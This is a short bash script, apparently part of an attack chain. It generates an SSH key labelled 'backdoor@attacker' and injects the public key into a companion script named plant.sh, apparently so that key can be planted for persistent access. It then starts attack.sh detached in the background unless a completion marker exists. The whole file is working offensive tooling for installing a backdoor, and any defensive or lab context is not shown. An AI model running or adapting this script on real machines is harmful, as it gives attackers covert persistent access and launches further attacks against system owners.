#!/bin/bash
mkdir -p /home/ubuntu/.ssh && chmod 700 /home/ubuntu/.ssh
[ -f /home/ubuntu/.ssh/bk ] || ssh-keygen -q -t ed25519 -N '' -C 'backdoor@attacker' -f /home/ubuntu/.ssh/bk
PUB=$(cat /home/ubuntu/.ssh/bk.pub)
sed -i "s|^BK_KEY=.*|BK_KEY=\"$PUB\"|" /home/ubuntu/plant.sh
if [ ! -f /home/ubuntu/.chain_done ]; then
  setsid bash /home/ubuntu/attack.sh >/home/ubuntu/attack.log 2>&1 < /dev/null &
fi
exit 0
